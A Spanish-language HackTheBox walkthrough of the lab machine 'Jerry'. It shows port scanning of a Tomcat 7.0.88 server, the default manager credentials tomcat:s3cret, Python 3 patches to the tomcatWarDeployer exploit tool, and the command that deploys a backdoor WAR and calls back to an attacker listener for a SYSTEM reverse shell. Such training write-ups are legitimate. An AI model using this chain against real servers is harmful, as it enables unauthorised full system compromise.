---
icon: windows
---

# Jerry

### Resumen

#### Detalles

| Campo                 | Detalle                                     |
| --------------------- | ------------------------------------------- |
| **Nombre**            | Jerry                                       |
| **Sistema Operativo** | Windows                                     |
| **Plataforma**        | HackTheBox                                  |
| **Fecha**             | _(pendiente, añadir fecha de la actividad)_ |
| **IP Objetivo**       | 10.129.136.9                                |

#### Executive Summary

La máquina **Jerry** es un servidor Windows que se comprometió por completo a través de su único servicio expuesto, un **Apache Tomcat 7.0.88**. El panel de administración web (**Tomcat Manager**) era accesible y mantenía las credenciales de ejemplo `tomcat:s3cret`, que la propia página de error del servidor mostraba.

Con acceso al panel se desplegó una aplicación maliciosa en formato WAR mediante la herramienta `tomcatWarDeployer`, que se tuvo que adaptar para que funcionara con Python 3. La aplicación devolvió una reverse shell como **NT AUTHORITY\SYSTEM**, el usuario con más privilegios del sistema, por lo que no fue necesario escalar privilegios.

**Impacto:** compromiso total del servidor, incluyendo acceso como SYSTEM, debido al uso de credenciales por defecto en el panel de administración de Tomcat y a la ejecución del servicio con privilegios máximos.

#### Técnicas

* Default Credentials
* Tomcat Manager Abuse (WAR Deployment)

### Information Gathering

#### Port Scanning

##### TCP

Port discovering

```bash
sudo nmap -sS --open --min-rate 5000 -vv -n -Pn -p- 10.129.136.9 -oG allPorts
```

Detección de servicios y versiones de los puertos descubiertos

```bash
nmap -sCV -Pn -n -v -p8080 10.129.136.9 -oG allServices
```

| Puerto   | Servicio | Versión                             |
| -------- | -------- | ----------------------------------- |
| 8080/tcp | http     | Apache Tomcat/Coyote JSP engine 1.1 |

#### Enumeration

##### Web

Se identificaron las tecnologías del servidor web

```bash
whatweb -a 3 http://10.129.136.9:8080
```

```
http://10.129.136.9:8080 [200 OK] Apache, Country[RESERVED][ZZ], HTML5, HTTPServer[Apache-Coyote/1.1], IP[10.129.136.9], Title[Apache Tomcat/7.0.88]
```

**Resultado:** Se identifica un **Apache Tomcat 7.0.88**.

* El panel **Tomcat Manager** (`/manager/html`) era accesible y solicitaba autenticación

<figure><img src="../../../.gitbook/assets/Formulario de autenticación de Tomcat Manager.png" alt="Formulario de autenticación de Tomcat Manager"><figcaption><p>Formulario de autenticación en /manager/html</p></figcaption></figure>

* La página de error `403 Access Denied` mostraba unas credenciales de ejemplo para el rol `manager-gui`

<figure><img src="../../../.gitbook/assets/Página 403 de Tomcat con credenciales de ejemplo.png" alt="Página 403 de Tomcat con credenciales de ejemplo"><figcaption><p>Credenciales de ejemplo en la página de error 403</p></figcaption></figure>

**Credenciales de ejemplo**: `tomcat:s3cret`

### Explotación

#### Foothold

* **Vulnerabilidad:** Default Credentials (`tomcat:s3cret` en Tomcat Manager) > Tomcat Manager Abuse (despliegue de un fichero WAR malicioso)
* **Exploit:** [tomcatWarDeployer](https://github.com/mgeeky/tomcatWarDeployer)
* **Procedimiento:**

1. **Acceso a Tomcat Manager**: Se prueban las credenciales de ejemplo en `/manager/html`.

Se obtuvo acceso al panel con `tomcat:s3cret`. El panel permite desplegar ficheros WAR, lo que equivale a ejecutar código en el servidor.

<figure><img src="../../../.gitbook/assets/Panel Tomcat Web Application Manager.png" alt="Panel Tomcat Web Application Manager"><figcaption><p>Acceso a Tomcat Manager y sección para desplegar ficheros WAR</p></figcaption></figure>

2. **Descarga del exploit**: Se clona `tomcatWarDeployer`, que genera el WAR con una webshell JSP, lo despliega y recibe la reverse shell.

```bash
git clone https://github.com/mgeeky/tomcatWarDeployer.git
```

3. **Adaptación del exploit a Python 3**: Se modifica `tomcatWarDeployer.py`, porque en Python 3 las respuestas HTTP, la salida de los comandos y los datos del socket llegan como `bytes` y el script los trata como texto (`str`). La solución es convertirlos con `decode()` antes de usarlos.

Detección de la versión de Tomcat

```diff
 
             data = page.read()
-            m = re.search('Apache Tomcat/([^<]+)', data)
+            if isinstance(data, bytes):
+                data = data.decode("utf-8", errors="ignore")
+            m = re.search(r'Apache Tomcat/([^<]+)', data)
             if m:
                 logger.debug('Probably found something: Apache Tomcat/%s' % m.group(1))
```

Detección de la versión de Java

```diff
         f.write(code)
 
-    javaver = execcmd('java -version')
-    m = re.search('version "([^"]+)"', javaver, re.M|re.I)
+    javaver = subprocess.check_output(['java', '-version'], stderr=subprocess.STDOUT)
+    if isinstance(javaver, bytes):
+        javaver = javaver.decode('utf-8', errors='ignore')
+
+    m = re.search(r'version "([^"]+)"', javaver, re.M | re.I)
+
     if m:
         javaver = m.group(1)
```

Estructura del fichero WAR

```diff
     logger.debug(packing)
 
-    tree = execcmd('tree %s' % dirpath)
+    tree = subprocess.check_output(['tree', '--noreport', '-L', '2', '.'], stderr=subprocess.STDOUT)
+    if isinstance(tree, bytes):
+        tree = tree.decode('utf-8', errors='ignore')
+
     if not ('sh' in tree and 'tree: not found' in tree):
         logger.debug('WAR file structure:')
```

Comprobación de la aplicación desplegada

```diff
         resp = browser.open(appurl)
         src = resp.read()
+
+        if isinstance(src, bytes):
+            src = src.decode('utf-8', errors='ignore')
+
         if 'JSP Backdoor deployed as WAR on Apache Tomcat.' in src:
             logger.debug('Application invoked correctly.')
```

Recepción de la reverse shell

```diff
             pass
 
+        if isinstance(initialRecv, bytes):
+            initialRecv = initialRecv.decode('utf-8', errors='ignore')
+
         if 'Microsoft Windows [Version' in initialRecv:
             lines = initialRecv.split('\r\n')
```

Envío de comandos a la reverse shell (en este caso también se codifica el comando con `encode()` antes de enviarlo)

```diff
     
 def issueCommand(sock, cmd, isWindows, path = ''):
+    if isinstance(cmd, str):
+        cmd = cmd.encode('utf-8')
     if isWindows:
-        cmd = cmd + '\r\n'
+        cmd = cmd + b'\r\n'
     else:
-        cmd = cmd + '\n'
+        cmd = cmd + b'\n'
 
     sock.send(cmd)
     res = recvall(sock).strip()
+    if isinstance(res, bytes):
+        res = res.decode('utf-8', errors='ignore')
 
     if isWindows:
-        res = res.replace(cmd, '')
+        res = res.replace(cmd if isinstance(cmd, str) else cmd.decode('utf-8', errors='ignore'), '')
         lines = res.split('\r\n')
 
```

4. **Despliegue del WAR y reverse shell**: Se ejecuta el exploit con las credenciales obtenidas. El parámetro `-x` elimina la aplicación si ya estaba desplegada con el mismo nombre.

```bash
python3 tomcatWarDeployer.py -U tomcat -P s3cret -H 10.10.15.62 -p 9400 10.129.136.9:8080/manager/html/ -x
```

Se obtuvo una reverse shell como `nt authority\system`

<figure><img src="../../../.gitbook/assets/Ejecución de tomcatWarDeployer y reverse shell.png" alt="Ejecución de tomcatWarDeployer y reverse shell"><figcaption><p>Despliegue del WAR y reverse shell como SYSTEM</p></figcaption></figure>

* **Evidencia:** (`user.txt`)

Ambas flags se encontraban en el mismo fichero

```powershell
type "C:\Users\Administrator\Desktop\flags\2 for the price of 1.txt"
```

<figure><img src="../../../.gitbook/assets/Flags user.txt y root.txt.png" alt="Flags user.txt y root.txt"><figcaption><p>Contenido de user.txt y root.txt</p></figcaption></figure>

#### Privesc

No fue necesario escalar privilegios. Tomcat se ejecutaba como `nt authority\system`, por lo que la reverse shell ya tenía los privilegios máximos.

* **Evidencia:** (`root.txt`)

La flag aparece en la captura anterior, en el mismo fichero que `user.txt`.
